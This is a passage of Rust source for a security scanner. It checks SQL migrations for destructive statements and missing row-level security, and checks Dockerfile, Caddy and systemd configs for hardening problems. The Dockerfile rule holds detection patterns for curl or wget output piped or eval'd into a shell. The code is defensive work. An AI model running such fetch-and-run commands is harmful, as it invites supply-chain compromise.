//! Deterministic SQL migration safety and infrastructure config hardening rules.

use std::collections::HashSet;

use crate::{Finding, Severity};

/// Repository-specific SQL migration settings for [`scan_content_with_options`].
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct InfraScanOptions {
    /// Additional directory names or relative prefixes (besides `migrations`)
    /// whose `.sql` files are checked as schema migrations.
    pub migration_dirs: Vec<String>,
    /// Additional SQL helper functions (matched case-insensitively as
    /// `SELECT <helper>('table')`) recognized as enabling row-level security.
    pub rls_helpers: Vec<String>,
}

fn matches_dir_segment(lower_path: &str, dir: &str) -> bool {
    lower_path
        .strip_prefix(dir)
        .is_some_and(|rest| rest.starts_with('/'))
        || lower_path.contains(&format!("/{dir}/"))
}

/// Normalize a configured migration directory path by splitting on `/`,
/// stripping leading `.` segments, rejecting `..` or dot-only segments,
/// collapsing empty segments, and rejoining with `/`.
fn normalize_migration_dir(raw: &str) -> Option<String> {
    let normalized = raw.trim().replace('\\', "/");
    let mut segments: Vec<String> = Vec::new();
    for seg in normalized.split('/') {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." || seg.bytes().all(|b| b == b'.') {
            return None;
        }
        segments.push(seg.to_ascii_lowercase());
    }
    (!segments.is_empty()).then(|| segments.join("/"))
}

fn is_migration_path(lower_path: &str, extra_dirs: &[String]) -> bool {
    if matches_dir_segment(lower_path, "migrations") {
        return true;
    }
    extra_dirs.iter().any(|raw| {
        normalize_migration_dir(raw).is_some_and(|norm| matches_dir_segment(lower_path, &norm))
    })
}

/// Scan SQL migrations and infrastructure config files (`Dockerfile`,
/// `Containerfile`, `*.service`, `Caddyfile`, `*.nft`) for operational and
/// security hazards.
pub fn scan_content(path: &str, content: &str) -> Vec<Finding> {
    scan_content_with_options(path, content, &InfraScanOptions::default())
}

/// Scan SQL migrations and infrastructure config files using custom
/// [`InfraScanOptions`].
pub fn scan_content_with_options(
    path: &str,
    content: &str,
    options: &InfraScanOptions,
) -> Vec<Finding> {
    let norm = path.replace('\\', "/");
    let lower_path = norm.to_ascii_lowercase();
    let base = norm.rsplit('/').next().unwrap_or(&norm);
    let lower_base = base.to_ascii_lowercase();

    let ext_is = |want: &str| {
        std::path::Path::new(&lower_base)
            .extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case(want))
    };

    if ext_is("sql") && is_migration_path(&lower_path, &options.migration_dirs) {
        return scan_sql_migration(path, content, options);
    }

    if matches!(lower_base.as_str(), "dockerfile" | "containerfile")
        || lower_base.starts_with("dockerfile.")
        || lower_base.starts_with("containerfile.")
        || ext_is("dockerfile")
        || ext_is("containerfile")
    {
        return scan_dockerfile(path, content);
    }

    if lower_base == "caddyfile" || ext_is("caddyfile") {
        return scan_caddyfile(path, content);
    }

    if ext_is("service") {
        return scan_systemd_unit(path, content);
    }

    if ext_is("nft") {
        return scan_nftables(path, content);
    }

    Vec::new()
}

/// Match a PostgreSQL dollar-quote delimiter (`$$` or `$tag$`) at `bytes[i..]`.
fn sql_dollar_tag(bytes: &[u8], i: usize) -> Option<&[u8]> {
    if bytes.get(i) != Some(&b'$') {
        return None;
    }
    if i > 0 && (bytes[i - 1].is_ascii_alphanumeric() || bytes[i - 1] == b'_') {
        return None;
    }
    if bytes.get(i + 1) == Some(&b'$') {
        return Some(&bytes[i..=i + 1]);
    }
    let first = *bytes.get(i + 1)?;
    if !(first.is_ascii_alphabetic() || first == b'_') {
        return None;
    }
    let mut j = i + 2;
    while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
        j += 1;
    }
    (bytes.get(j) == Some(&b'$')).then(|| &bytes[i..=j])
}

/// Split SQL into statements while stripping `--` line comments, nested
/// `/* ... */` block comments, and keeping single-quoted (`'...'`, `E'...'`)
/// and PostgreSQL `$tag$...$tag$` dollar-quoted literals intact.
#[allow(
    clippy::too_many_lines,
    reason = "complete PostgreSQL lexical statement splitter (nested comments, E-strings, dollar quotes)"
)]
fn sql_statements(content: &str) -> Vec<(usize, String)> {
    let bytes = content.as_bytes();
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut stmt_line = 1usize;
    let mut line = 1usize;
    let mut i = 0usize;
    let mut block_comment_depth = 0usize;

    while i < bytes.len() {
        let b = bytes[i];
        if block_comment_depth > 0 {
            if b == b'/' && bytes.get(i + 1) == Some(&b'*') {
                block_comment_depth += 1;
                i += 2;
            } else if b == b'*' && bytes.get(i + 1) == Some(&b'/') {
                block_comment_depth -= 1;
                i += 2;
                if block_comment_depth == 0 {
                    cur.push(' ');
                }
            } else {
                if b == b'\n' {
                    line += 1;
                }
                i += 1;
            }
            continue;
        }
        // Line comment `--`
        if b == b'-' && bytes.get(i + 1) == Some(&b'-') {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            cur.push(' ');
            continue;
        }
        // Nested block comment `/* ... */`
        if b == b'/' && bytes.get(i + 1) == Some(&b'*') {
            block_comment_depth = 1;
            i += 2;
            continue;
        }
        // Dollar-quoted literal `$$...$$` or `$tag$...$tag$`
        if b == b'$'
            && let Some(tag) = sql_dollar_tag(bytes, i)
        {
            if cur.trim().is_empty() {
                stmt_line = line;
            }
            let tag_len = tag.len();
            i += tag_len;
            while i < bytes.len() {
                if bytes[i..].starts_with(tag) {
                    i += tag_len;
                    break;
                }
                if bytes[i] == b'\n' {
                    line += 1;
                }
                i += 1;
            }
            // Emit placeholder literal so semicolons/keywords inside dollar quotes never leak.
            cur.push_str("''");
            continue;
        }
        // Single-quoted string (`'...'` or PostgreSQL C-escape `E'...'`)
        if b == b'\'' {
            if cur.trim().is_empty() {
                stmt_line = line;
            }
            let c_escape = i > 0
                && matches!(bytes[i - 1], b'E' | b'e')
                && (i == 1 || !(bytes[i - 2].is_ascii_alphanumeric() || bytes[i - 2] == b'_'));
            cur.push('\'');
            i += 1;
            while i < bytes.len() {
                let c = bytes[i];
                if c == b'\n' {
                    line += 1;
                }
                if c_escape && c == b'\\' {
                    cur.push('\\');
                    i += 1;
                    if i < bytes.len() {
                        if bytes[i] == b'\n' {
                            line += 1;
                        }
                        if let Some(ch) = content[i..].chars().next() {
                            cur.push(ch);
                            i += ch.len_utf8();
                        }
                    }
                    continue;
                }
                if c == b'\'' {
                    cur.push('\'');
                    i += 1;
                    if bytes.get(i) == Some(&b'\'') {
                        cur.push('\'');
                        i += 1;
                        continue;
                    }
                    break;
                }
                if let Some(ch) = content[i..].chars().next() {
                    cur.push(ch);
                    i += ch.len_utf8();
                } else {
                    i += 1;
                }
            }
            continue;
        }
        if b == b';' {
            let trimmed = cur.trim();
            if !trimmed.is_empty() {
                out.push((stmt_line, trimmed.to_owned()));
            }
            cur.clear();
            i += 1;
            continue;
        }
        if b == b'\n' {
            line += 1;
            cur.push(' ');
            i += 1;
            continue;
        }
        if let Some(ch) = content[i..].chars().next() {
            if cur.trim().is_empty() && !ch.is_ascii_whitespace() {
                stmt_line = line;
            }
            cur.push(if ch.is_ascii_whitespace() { ' ' } else { ch });
            i += ch.len_utf8();
        } else {
            i += 1;
        }
    }
    let trimmed = cur.trim();
    if !trimmed.is_empty() {
        out.push((stmt_line, trimmed.to_owned()));
    }
    out
}

/// Split `s` on commas that are outside parentheses and single-quoted SQL literals.
fn split_top_level_commas(s: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let mut start = 0usize;
    let mut depth = 0usize;
    let mut in_quote = false;
    let mut iter = s.char_indices().peekable();
    while let Some((idx, ch)) = iter.next() {
        if in_quote {
            if ch == '\'' {
                if iter.peek().is_some_and(|(_, next)| *next == '\'') {
                    iter.next();
                } else {
                    in_quote = false;
                }
            }
            continue;
        }
        match ch {
            '\'' => in_quote = true,
            '(' => depth += 1,
            ')' => depth = depth.saturating_sub(1),
            ',' if depth == 0 => {
                parts.push(&s[start..idx]);
                start = idx + 1;
            }
            _ => {}
        }
    }
    parts.push(&s[start..]);
    parts
}

fn collapse_ws_lower(s: &str) -> String {
    s.split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_ascii_lowercase()
}

fn strip_single_quoted_literals(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    let mut in_quote = false;
    while let Some(ch) = chars.next() {
        if in_quote {
            if ch == '\'' {
                if chars.peek() == Some(&'\'') {
                    chars.next();
                } else {
                    in_quote = false;
                    out.push(' ');
                }
            }
        } else if ch == '\'' {
            in_quote = true;
            out.push(' ');
        } else {
            out.push(ch);
        }
    }
    out
}

fn normalize_sql_table(raw: &str) -> String {
    raw.trim()
        .rsplit('.')
        .next()
        .unwrap_or(raw)
        .trim()
        .trim_matches('"')
        .trim()
        .to_owned()
}

fn normalize_rls_helper_name(raw: &str) -> Option<String> {
    let stripped = raw
        .trim()
        .trim_end_matches("()")
        .trim_end()
        .trim_end_matches('(')
        .trim_end();
    let parts: Vec<String> = stripped
        .split('.')
        .map(|seg| seg.trim().trim_matches('"').trim().to_ascii_lowercase())
        .collect();
    if parts.is_empty() || parts.len() > 2 || parts.iter().any(String::is_empty) {
        return None;
    }
    Some(parts.join("."))
}

/// Given `s` starting with `'('`, return the slice strictly inside its matching
/// balanced parentheses, respecting single-quoted SQL literals (`'...'` with `''`).
fn extract_balanced_parens(s: &str) -> Option<&str> {
    if !s.starts_with('(') {
        return None;
    }
    let mut depth = 0usize;
    let mut in_quote = false;
    let mut iter = s.char_indices().peekable();
    while let Some((idx, ch)) = iter.next() {
        if in_quote {
            if ch == '\'' {
                if iter.peek().is_some_and(|(_, next)| *next == '\'') {
                    iter.next();
                } else {
                    in_quote = false;
                }
            }
            continue;
        }
        match ch {
            '\'' => in_quote = true,
            '(' => depth += 1,
            ')' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return Some(&s[1..idx]);
                }
            }
            _ => {}
        }
    }
    None
}

/// Parse a standalone single-quoted SQL string literal (optionally followed by a
/// simple PostgreSQL type cast like `::regclass` or `::text`). Rejects arbitrary
/// expressions, concatenations, function calls, or non-string arguments.
fn parse_sql_single_quoted_arg(arg: &str) -> Option<String> {
    let rest = arg.trim().strip_prefix('\'')?;
    let mut out = String::new();
    let mut iter = rest.char_indices().peekable();
    let mut close_idx = None;
    while let Some((idx, ch)) = iter.next() {
        if ch == '\'' {
            if iter.peek().is_some_and(|(_, next)| *next == '\'') {
                out.push('\'');
                iter.next();
            } else {
                close_idx = Some(idx);
                break;
            }
        } else {
            out.push(ch);
        }
    }
    let close = close_idx?;
    let tail = rest[close + 1..].trim();
    if !tail.is_empty() {
        let cast_type = tail.strip_prefix("::")?.trim();
        let valid_cast = !cast_type.is_empty()
            && cast_type
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'"'));
        if !valid_cast {
            return None;
        }
    }
    Some(out)
}

fn callee_matches_helper(callee_raw: &str, helpers: &[String]) -> bool {
    let parts: Vec<&str> = callee_raw
        .trim()
        .split('.')
        .map(|p| p.trim().trim_matches('"'))
        .collect();
    if parts.is_empty()
        || parts.len() > 2
        || parts.iter().any(|p| {
            p.is_empty()
                || !p
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$'))
        })
    {
        return false;
    }
    let joined = parts.join(".");
    let fn_only = parts[parts.len() - 1];
    helpers.iter().any(|helper| {
        if helper.contains('.') {
            joined == *helper
        } else {
            fn_only == *helper
        }
    })
}

/// Extract normalized table names from `SELECT [schema.]<helper>('<table>'[, ...])`
/// expressions strictly bounded inside each helper call's balanced parentheses.
fn extract_rls_helper_tables(after_select: &str, helpers: &[String]) -> Vec<String> {
    let mut tables = Vec::new();
    if helpers.is_empty() {
        return tables;
    }
    for item in split_top_level_commas(after_select) {
        let expr = item.trim_start();
        let Some(open_idx) = expr.find('(') else {
            continue;
        };
        if !callee_matches_helper(&expr[..open_idx], helpers) {
            continue;
        }
        let Some(args_inner) = extract_balanced_parens(&expr[open_idx..]) else {
            continue;
        };
        let Some(first_arg) = split_top_level_commas(args_inner).into_iter().next() else {
            continue;
        };
        if let Some(raw_tbl) = parse_sql_single_quoted_arg(first_arg) {
            let tbl = normalize_sql_table(&raw_tbl);
            if !tbl.is_empty() {
                tables.push(tbl);
            }
        }
    }
    tables
}

/// Parses `ALTER TABLE [IF EXISTS] [ONLY] <table> <actions>` returning `(table_name, actions)`.
fn parse_alter_table(norm: &str) -> Option<(String, &str)> {
    let mut rest = norm.strip_prefix("alter table ")?.trim_start();
    if let Some(after) = rest.strip_prefix("if exists ") {
        rest = after.trim_start();
    }
    if let Some(after) = rest.strip_prefix("only ") {
        rest = after.trim_start();
    }
    let end = rest.find(char::is_whitespace)?;
    let tbl = normalize_sql_table(&rest[..end]);
    let actions = rest[end..].trim_start();
    (!tbl.is_empty()).then_some((tbl, actions))
}

/// Returns true if an `ADD [COLUMN]` clause specifies a column `DEFAULT` value
/// (ignoring single-quoted literals and FK actions like `ON DELETE SET DEFAULT`).
fn clause_has_column_default(clause: &str) -> bool {
    let stripped = strip_single_quoted_literals(clause);
    let tokens: Vec<&str> = stripped.split_whitespace().collect();
    for (idx, &tok) in tokens.iter().enumerate() {
        if tok == "default" {
            let preceded_by_set = idx > 0 && tokens[idx - 1] == "set";
            if !preceded_by_set {
                return true;
            }
        }
    }
    false
}

#[allow(
    clippy::too_many_lines,
    reason = "checks destructive DDL, locking ADD COLUMN NOT NULL, and per-table org_id RLS"
)]
fn scan_sql_migration(path: &str, content: &str, options: &InfraScanOptions) -> Vec<Finding> {
    let mut findings = Vec::new();
    let stmts = sql_statements(content);
    let helpers: Vec<String> = options
        .rls_helpers
        .iter()
        .filter_map(|h| normalize_rls_helper_name(h))
        .collect();

    // Collect every table that explicitly enables RLS in this migration.
    let mut rls_tables: HashSet<String> = HashSet::new();
    for (_, raw) in &stmts {
        let norm = collapse_ws_lower(raw);
        if let Some(after_select) = norm.strip_prefix("select ") {
            rls_tables.extend(extract_rls_helper_tables(after_select, &helpers));
        }
        if let Some((tbl, actions)) = parse_alter_table(&norm)
            && actions.contains("enable row level security")
        {
            rls_tables.insert(tbl);
        }
    }

    for (line, raw) in &stmts {
        let norm = collapse_ws_lower(raw);

        if norm.starts_with("truncate ") {
            findings.push(Finding {
                rule_code: "sec:sql_migration_safety".to_owned(),
                pattern_key: "sql_migration_safety".to_owned(),
                severity: Severity::Warn,
                path: path.to_owned(),
                line: *line,
                title: "Destructive TRUNCATE in SQL migration".to_owned(),
                detail: "TRUNCATE in a schema migration deletes live production rows and takes an ACCESS EXCLUSIVE lock.".to_owned(),
            });
        } else if norm.starts_with("drop table ") {
            findings.push(Finding {
                rule_code: "sec:sql_migration_safety".to_owned(),
                pattern_key: "sql_migration_safety".to_owned(),
                severity: Severity::Warn,
                path: path.to_owned(),
                line: *line,
                title: "Destructive DROP TABLE in SQL migration".to_owned(),
                detail: "DROP TABLE in a migration permanently discards data and breaks older app binaries during rolling deploys.".to_owned(),
            });
        }

        // Statement-level `ALTER TABLE ... ADD [COLUMN] ... NOT NULL` without `DEFAULT`
        // and `ALTER TABLE ... ADD [COLUMN] org_id` without RLS.
        if let Some((tbl, actions)) = parse_alter_table(&norm) {
            let mut reported_not_null = false;
            let mut reported_org_id_rls = false;
            for clause in split_top_level_commas(actions) {
                let ct = clause.trim_start();
                let clause_tokens: Vec<&str> = ct.split_whitespace().collect();
                let is_add_col = if clause_tokens.first() == Some(&"add") {
                    !matches!(
                        clause_tokens.get(1).copied(),
                        Some("constraint" | "primary" | "unique" | "foreign" | "check" | "exclude")
                    )
                } else {
                    false
                };
                if !is_add_col {
                    continue;
                }
                let col_name_idx = if clause_tokens.get(1) == Some(&"column") {
                    if clause_tokens.get(2..5) == Some(["if", "not", "exists"].as_slice()) {
                        5
                    } else {
                        2
                    }
                } else if clause_tokens.get(1..4) == Some(["if", "not", "exists"].as_slice()) {
                    4
                } else {
                    1
                };
                if !reported_org_id_rls
                    && clause_tokens
                        .get(col_name_idx)
                        .is_some_and(|c| c.trim_matches('"') == "org_id")
                    && !rls_tables.contains(&tbl)
                {
                    reported_org_id_rls = true;
                    findings.push(Finding {
                        rule_code: "sec:sql_migration_safety".to_owned(),
                        pattern_key: "sql_migration_safety".to_owned(),
                        severity: Severity::Block,
                        path: path.to_owned(),
                        line: *line,
                        title: "Org-scoped column added without row-level security".to_owned(),
                        detail: format!(
                            "Migration adds `org_id` to `{tbl}` without enabling row-level security (`ENABLE ROW LEVEL SECURITY`)."
                        ),
                    });
                }
                let has_not_null = clause_tokens.windows(2).any(|w| w == ["not", "null"]);
                if !reported_not_null && has_not_null && !clause_has_column_default(ct) {
                    reported_not_null = true;
                    findings.push(Finding {
                        rule_code: "sec:sql_migration_safety".to_owned(),
                        pattern_key: "sql_migration_safety".to_owned(),
                        severity: Severity::Block,
                        path: path.to_owned(),
                        line: *line,
                        title: "Locking ADD COLUMN NOT NULL without DEFAULT".to_owned(),
                        detail: "Adding a NOT NULL column without a DEFAULT fails on non-empty tables and breaks zero-downtime deploys.".to_owned(),
                    });
                }
            }
        }

        // Per-table check: `CREATE [UNLOGGED] TABLE ... (..., org_id ...)` must enable RLS.
        if (norm.starts_with("create table ") || norm.starts_with("create unlogged table "))
            && let Some((table_name, body)) = parse_create_table(&norm)
            && has_org_id_column(body)
            && !rls_tables.contains(&table_name)
        {
            findings.push(Finding {
                rule_code: "sec:sql_migration_safety".to_owned(),
                pattern_key: "sql_migration_safety".to_owned(),
                severity: Severity::Block,
                path: path.to_owned(),
                line: *line,
                title: "Org-scoped table created without row-level security".to_owned(),
                detail: format!(
                    "Migration creates org-scoped table `{table_name}` without enabling row-level security (`ENABLE ROW LEVEL SECURITY`)."
                ),
            });
        }
    }

    findings
}

fn parse_create_table(norm: &str) -> Option<(String, &str)> {
    let paren = norm.find('(')?;
    let header = &norm[..paren];
    let body = &norm[paren + 1..];
    let name = normalize_sql_table(header.split_whitespace().last()?);
    (!name.is_empty()).then_some((name, body))
}

fn has_org_id_column(body: &str) -> bool {
    split_top_level_commas(body).into_iter().any(|col| {
        let first = col
            .split_whitespace()
            .next()
            .unwrap_or("")
            .trim_matches('"');
        first == "org_id"
    })
}

/// Strip leading `RUN` instruction and `BuildKit` flags (`--mount=...`, `--network=...`,
/// `--security=...`) returning the shell script body if the instruction is a `RUN`.
fn extract_dockerfile_run_body(stmt: &str) -> Option<String> {
    let trimmed = stmt.trim();
    let rest = if trimmed.len() >= 4
        && trimmed[..3].eq_ignore_ascii_case("run")
        && trimmed.as_bytes()[3].is_ascii_whitespace()
    {
        trimmed[3..].trim_start()
    } else {
        return None;
    };
    let mut cur = rest;
    while cur.starts_with("--") {
        let end = cur.find(char::is_whitespace)?;
        cur = cur[end..].trim_start();
    }
    // Exec-form `RUN ["sh", "-c", "<script>"]` / `RUN ["/bin/bash", "-lc", "<script>"]`.
    if cur.starts_with('[')
        && let Ok(argv) = serde_json::from_str::<Vec<String>>(cur)
        && argv.len() >= 3
        && is_shell_binary(&argv[0])
        && argv[1].starts_with('-')
        && argv[1].contains('c')
    {
        return Some(argv[2].clone());
    }
    Some(cur.to_owned())
}

fn shell_basename(tok: &str) -> &str {
    let stripped = tok.trim_matches(['"', '\'']);
    stripped.rsplit('/').next().unwrap_or(stripped)
}

fn is_shell_binary(tok: &str) -> bool {
    matches!(
        shell_basename(tok).to_ascii_lowercase().as_str(),
        "sh" | "bash" | "dash" | "ash" | "zsh" | "ksh"
    )
}

fn is_download_binary(tok: &str) -> bool {
    matches!(
        shell_basename(tok).to_ascii_lowercase().as_str(),
        "curl" | "wget"
    )
}

/// Split a shell command string on unquoted list separators (`&&`, `||`, `;`, `\n`,
/// or background `&` when not part of `>&`/`<&`/`&>`), preserving quotes and escapes.
fn split_shell_pipelines(script: &str) -> Vec<&str> {
    let bytes = script.as_bytes();
    let mut out = Vec::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    while i < bytes.len() {
        let b = bytes[i];
        if in_single {
            if b == b'\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == b'"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if b == b'\\' && i + 1 < bytes.len() {
            i += 2;
            continue;
        }
        match b {
            b'\'' => {
                in_single = true;
                i += 1;
            }
            b'"' => {
                in_double = true;
                i += 1;
            }
            b';' | b'\n' => {
                let seg = script[start..i].trim();
                if !seg.is_empty() {
                    out.push(seg);
                }
                i += 1;
                start = i;
            }
            b'&' if bytes.get(i + 1) == Some(&b'&') => {
                let seg = script[start..i].trim();
                if !seg.is_empty() {
                    out.push(seg);
                }
                i += 2;
                start = i;
            }
            b'|' if bytes.get(i + 1) == Some(&b'|') => {
                let seg = script[start..i].trim();
                if !seg.is_empty() {
                    out.push(seg);
                }
                i += 2;
                start = i;
            }
            _ => i += 1,
        }
    }
    let tail = script[start..].trim();
    if !tail.is_empty() {
        out.push(tail);
    }
    out
}

/// Split one pipeline on unquoted single `|` (ignoring `|&` is treated as pipe too).
fn split_pipe_stages(pipeline: &str) -> Vec<&str> {
    let bytes = pipeline.as_bytes();
    let mut out = Vec::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    let mut paren_depth = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if in_single {
            if b == b'\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == b'"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if b == b'\\' && i + 1 < bytes.len() {
            i += 2;
            continue;
        }
        match b {
            b'\'' => in_single = true,
            b'"' => in_double = true,
            b'(' => paren_depth += 1,
            b')' => paren_depth = paren_depth.saturating_sub(1),
            b'|' if paren_depth == 0 && bytes.get(i + 1) != Some(&b'|') => {
                let stage = pipeline[start..i].trim();
                if !stage.is_empty() {
                    out.push(stage);
                }
                i += if bytes.get(i + 1) == Some(&b'&') {
                    2
                } else {
                    1
                };
                start = i;
                continue;
            }
            _ => {}
        }
        i += 1;
    }
    let tail = pipeline[start..].trim();
    if !tail.is_empty() {
        out.push(tail);
    }
    out
}

fn is_env_assignment_tok(tok: &str) -> bool {
    let Some((name, _)) = tok.split_once('=') else {
        return false;
    };
    !name.is_empty()
        && name
            .bytes()
            .next()
            .is_some_and(|b| b.is_ascii_alphabetic() || b == b'_')
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

/// Extract the effective executable token of a shell pipeline stage, skipping
/// leading `VAR=val` assignments, subshell grouping `(`, and common wrapper
/// commands (`env`, `sudo`, `command`, `exec`, `nohup`, `time`, `nice`, `timeout`).
fn stage_command(stage: &str) -> Option<&str> {
    let trimmed = stage.trim_start_matches([' ', '\t', '(', '{', '!']);
    let mut tokens = trimmed.split_whitespace();
    while let Some(tok) = tokens.next() {
        if is_env_assignment_tok(tok) {
            continue;
        }
        let base = shell_basename(tok).to_ascii_lowercase();
        match base.as_str() {
            "env" => {
                // Skip `env` flags (`-S`, `-i`, `-u VAR`) and `KEY=VAL` pairs.
                while let Some(next) = tokens.next() {
                    if is_env_assignment_tok(next) {
                        continue;
                    }
                    if next == "-u" || next == "--unset" {
                        let _ = tokens.next();
                        continue;
                    }
                    if next.starts_with('-') {
                        continue;
                    }
                    return Some(next);
                }
                return None;
            }
            "sudo" | "doas" => {
                while let Some(next) = tokens.next() {
                    if is_env_assignment_tok(next) {
                        continue;
                    }
                    if matches!(next, "-u" | "-g" | "-C" | "-p" | "-h" | "-r" | "-t") {
                        let _ = tokens.next();
                        continue;
                    }
                    if next.starts_with('-') {
                        continue;
                    }
                    return Some(next);
                }
                return None;
            }
            "command" | "exec" | "nohup" | "time" => {
                // Consume flags like `-p` / `-a name` and advance to wrapped command.
            }
            "nice" | "timeout" => {
                // Skip flags and duration/niceness positional argument before the command.
                while let Some(next) = tokens.next() {
                    if next.starts_with('-') {
                        if matches!(next, "-n" | "-k" | "-s") {
                            let _ = tokens.next();
                        }
                        continue;
                    }
                    if base == "timeout" && next.bytes().next().is_some_and(|b| b.is_ascii_digit())
                    {
                        continue;
                    }
                    return Some(next);
                }
                return None;
            }
            _ => return Some(tok),
        }
    }
    None
}

/// Detect process substitution (`sh <(curl ...)`, `bash <(wget ...)`) or
/// `eval "$(curl ...)"` / `eval "$(wget ...)"` within one command.
fn has_process_sub_or_eval_download(pipeline: &str) -> bool {
    let lower = collapse_ws_lower(pipeline);
    for shell in ["sh", "bash", "dash", "ash", "zsh", "ksh"] {
        for dl in ["curl", "wget"] {
            let needle = format!("{shell} <({dl}");
            if let Some(pos) = lower.find(&needle) {
                let boundary_before = pos == 0
                    || !lower.as_bytes()[pos - 1].is_ascii_alphanumeric()
                        && lower.as_bytes()[pos - 1] != b'_';
                let after = pos + needle.len();
                let boundary_after = lower
                    .as_bytes()
                    .get(after)
                    .is_none_or(u8::is_ascii_whitespace);
                if boundary_before && boundary_after {
                    return true;
                }
            }
        }
    }
    stage_command(pipeline).is_some_and(|cmd| shell_basename(cmd).eq_ignore_ascii_case("eval"))
        && (lower.contains("$(curl ")
            || lower.contains("$(wget ")
            || lower.contains("`curl ")
            || lower.contains("`wget "))
}

/// True when a Dockerfile `RUN` statement pipes `curl` or `wget` directly (or
/// through filter stages like `tee`/`gunzip`) into a shell interpreter, or
/// executes a remote download via process substitution / `eval`.
///
/// Checksum-verified flows such as `curl -o /tmp/a.tgz ... && echo "$sha  /tmp/a.tgz" | sha256sum -c -`
/// are NOT flagged because `sha256sum` is not a shell interpreter and the `curl`
/// command is not piped into a shell.
fn dockerfile_run_pipes_remote_to_shell(stmt: &str) -> bool {
    let Some(body) = extract_dockerfile_run_body(stmt) else {
        return false;
    };
    for pipeline in split_shell_pipelines(&body) {
        if has_process_sub_or_eval_download(pipeline) {
            return true;
        }
        let stages = split_pipe_stages(pipeline);
        if stages.len() < 2 {
            continue;
        }
        let mut saw_download = false;
        for stage in stages {
            let Some(cmd) = stage_command(stage) else {
                continue;
            };
            if is_download_binary(cmd) {
                saw_download = true;
            } else if saw_download && is_shell_binary(cmd) {
                return true;
            }
        }
    }
    false
}

fn scan_dockerfile(path: &str, content: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut logical = String::new();
    let mut start_line = 1usize;

    let mut flush = |line_no: usize, stmt: &str| {
        let trimmed = stmt.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            return;
        }
        if dockerfile_run_pipes_remote_to_shell(trimmed) {
            findings.push(Finding {
                rule_code: "sec:infra_config".to_owned(),
                pattern_key: "infra_config".to_owned(),
                severity: Severity::Block,
                path: path.to_owned(),
                line: line_no,
                title: "Remote script piped directly to shell in Dockerfile".to_owned(),
                detail: "Piping curl/wget directly into sh/bash skips checksum verification and enables supply-chain compromise.".to_owned(),
            });
        }
        let lower = collapse_ws_lower(trimmed);
        if lower.starts_with("add ") && (lower.contains(" http://") || lower.contains("\"http://"))
        {
            findings.push(Finding {
                rule_code: "sec:infra_config".to_owned(),
                pattern_key: "infra_config".to_owned(),
                severity: Severity::Block,
                path: path.to_owned(),
                line: line_no,
                title: "Cleartext HTTP ADD in Dockerfile".to_owned(),
                detail: "Fetching build assets over unencrypted `http://` allows MITM tampering."
                    .to_owned(),
            });
        }
    };

    for (idx, raw) in content.lines().enumerate() {
        let t = raw.trim();
        // Comments never continue onto the next line in Dockerfiles (even if ending in `\`).
        if t.starts_with('#') {
            continue;
        }
        if logical.is_empty() {
            start_line = idx + 1;
        }
        if let Some(cont) = t.strip_suffix('\\') {
            logical.push_str(cont);
            logical.push(' ');
        } else {
            logical.push_str(t);
            flush(start_line, &logical);
            logical.clear();
        }
    }
    if !logical.is_empty() {
        flush(start_line, &logical);
    }
    findings
}

fn scan_caddyfile(path: &str, content: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    for (idx, raw) in content.lines().enumerate() {
        let no_comment = raw.split('#').next().unwrap_or(raw).trim();
        if no_comment.is_empty() {
            continue;
        }
        let tokens: Vec<String> = no_comment
            .replace(['{', '}'], " ")
            .split_whitespace()
            .map(|t| t.trim_matches(['"', '\'']).to_ascii_lowercase())
            .filter(|t| !t.is_empty())
            .collect();
        for w in tokens.windows(2) {
            if w[0] == "admin" {
                let addr = w[1]
                    .strip_prefix("tcp/")
                    .or_else(|| w[1].strip_prefix("tcp4/"))
                    .or_else(|| w[1].strip_prefix("tcp6/"))
                    .unwrap_or(w[1].as_str());
                if addr.starts_with("0.0.0.0")
                    || addr.starts_with("[::]")
                    || addr.starts_with("[::0]")
                    || addr.starts_with(':')
                {
                    findings.push(Finding {
                        rule_code: "sec:infra_config".to_owned(),
                        pattern_key: "infra_config".to_owned(),
                        severity: Severity::Block,
                        path: path.to_owned(),
                        line: idx + 1,
                        title: "Caddy admin API bound to all interfaces".to_owned(),
                        detail: "Binding Caddy's unauthenticated admin API to `0.0.0.0`, `[::]`, or `:port` exposes full proxy reconfiguration to the network.".to_owned(),
                    });
                }
            }
            if w[0] == "auto_https" && w[1] == "off" {
                findings.push(Finding {
                    rule_code: "sec:infra_config".to_owned(),
                    pattern_key: "infra_config".to_owned(),
                    severity: Severity::Warn,
                    path: path.to_owned(),
                    line: idx + 1,
                    title: "Caddy automatic HTTPS disabled".to_owned(),
                    detail: "`auto_https off` disables automatic TLS provisioning and HTTP-to-HTTPS redirects.".to_owned(),
                });
            }
        }
    }
    findings
}

fn scan_systemd_unit(path: &str, content: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut in_service = false;
    let mut has_service_section = false;
    let mut has_no_new_privs = false;
    let mut service_line = 1usize;

    for (idx, raw) in content.lines().enumerate() {
        let trimmed = raw.trim();
